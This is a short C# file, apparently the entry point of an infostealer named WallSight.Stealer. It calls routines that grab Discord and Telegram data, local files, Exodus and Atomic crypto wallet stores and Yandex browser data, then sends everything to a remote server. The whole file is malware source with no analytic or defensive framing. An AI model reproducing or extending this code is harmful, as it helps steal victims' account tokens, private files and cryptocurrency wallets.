using WallSight.Stealer.Core;
using WallSight.Stealer.Core.Browsers;
using WallSight.Stealer.Network;

namespace WallSight.Stealer
{
    public class Program
    {
        static async Task Main(string[] args)
        {
            DiscordGrabber.Extract();
            TelegramGrabber.Extract();
            FileGrabber.Extract();
            CryptoGrabber.Extract("Exodus", @"Exodus\exodus.wallet");
            CryptoGrabber.Extract("Atomic", @"atomic\Local Storage\leveldb");
            YandexGrabber.Extract();
            await Sender.SendToServer();
            Console.ReadLine();
        }
    }
}
